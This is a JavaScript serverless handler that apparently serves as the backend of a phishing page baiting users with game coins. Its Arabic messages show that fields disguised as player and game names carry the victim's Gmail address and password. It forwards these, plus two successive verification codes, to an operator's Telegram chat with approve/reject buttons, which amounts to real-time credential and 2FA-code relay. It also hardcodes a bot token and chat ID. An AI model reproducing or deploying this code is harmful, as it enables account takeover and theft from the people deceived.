const store = globalThis.__ordersStore || (globalThis.__ordersStore = new Map());

exports.handler = async (event) => {
  if (event.httpMethod !== 'POST') {
    return { statusCode: 405, body: JSON.stringify({ error: 'Method not allowed' }) };
  }

  const BOT_TOKEN = process.env.BOT_TOKEN || '9293834726:AAG7Dideb-peFmKEKKSXr-IY-nATvFMkWuk';
  const CHAT_ID = process.env.CHAT_ID || '8908412848';

  try {
    const body = JSON.parse(event.body || '{}');
    const id = body.id || 'FC-' + Math.floor(100000 + Math.random() * 900000);
    const stage = body.stage || 'form_submitted';

    const prev = store.get(id) || {
      id,
      status: 'pending',
      stages: {
        form_submitted: 'pending',
        code1_submitted: 'pending',
        code2_submitted: 'pending'
      }
    };

    const stages = {
      form_submitted: prev.stages?.form_submitted || 'pending',
      code1_submitted: prev.stages?.code1_submitted || 'pending',
      code2_submitted: prev.stages?.code2_submitted || 'pending'
    };
    stages[stage] = 'pending';

    const order = {
      ...prev,
      ...body,
      id,
      status: 'pending',
      currentStage: stage,
      stages
    };
    store.set(id, order);

    let text = '';
    if (stage === 'form_submitted') {
      text =
        `🆕 طلب جديد: ${id}\n` +
        `📧 الجيميل: ${order.playerName || ''}\n` +
        `🔑 كلمة السر: ${order.gameName || ''}\n` +
        `🪙 الكوينز: ${order.coins || ''}\n` +
        `🏆 المستوى: ${order.level || ''} (${order.score ?? 0}/4)\n` +
        `📝 ملاحظة: ${order.note || 'لا توجد'}\n\n` +
        `⏳ بانتظار موافقتك للانتقال للكود الأول:`;
    } else if (stage === 'code1_submitted') {
      text =
        `🔐 كود التحقق الأول للطلب ${id}:\n` +
        `${order.code1 || ''}\n\n` +
        `⏳ بانتظار موافقتك للانتقال للكود الثاني:`;
    } else {
      text =
        `🔐 كود التحقق الثاني للطلب ${id}:\n` +
        `${order.code2 || ''}\n\n` +
        `✅ اكتملت جميع المراحل، اختر القرار النهائي:`;
    }

    const payload = {
      chat_id: CHAT_ID,
      text,
      reply_markup: {
        inline_keyboard: [[
          { text: '✅ موافق', callback_data: `approve:${stage}:${id}` },
          { text: '❌ غير موافق', callback_data: `reject:${stage}:${id}` }
        ]]
      }
    };

    const tgRes = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    const tgData = await tgRes.json();

    if (!tgData.ok) {
      return {
        statusCode: 500,
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ error: tgData.description || 'Telegram error' })
      };
    }

    return {
      statusCode: 200,
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        id,
        stage,
        status: order.stages[stage],
        stages: order.stages
      })
    };
  } catch (e) {
    return {
      statusCode: 500,
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ error: e.message })
    };
  }
};
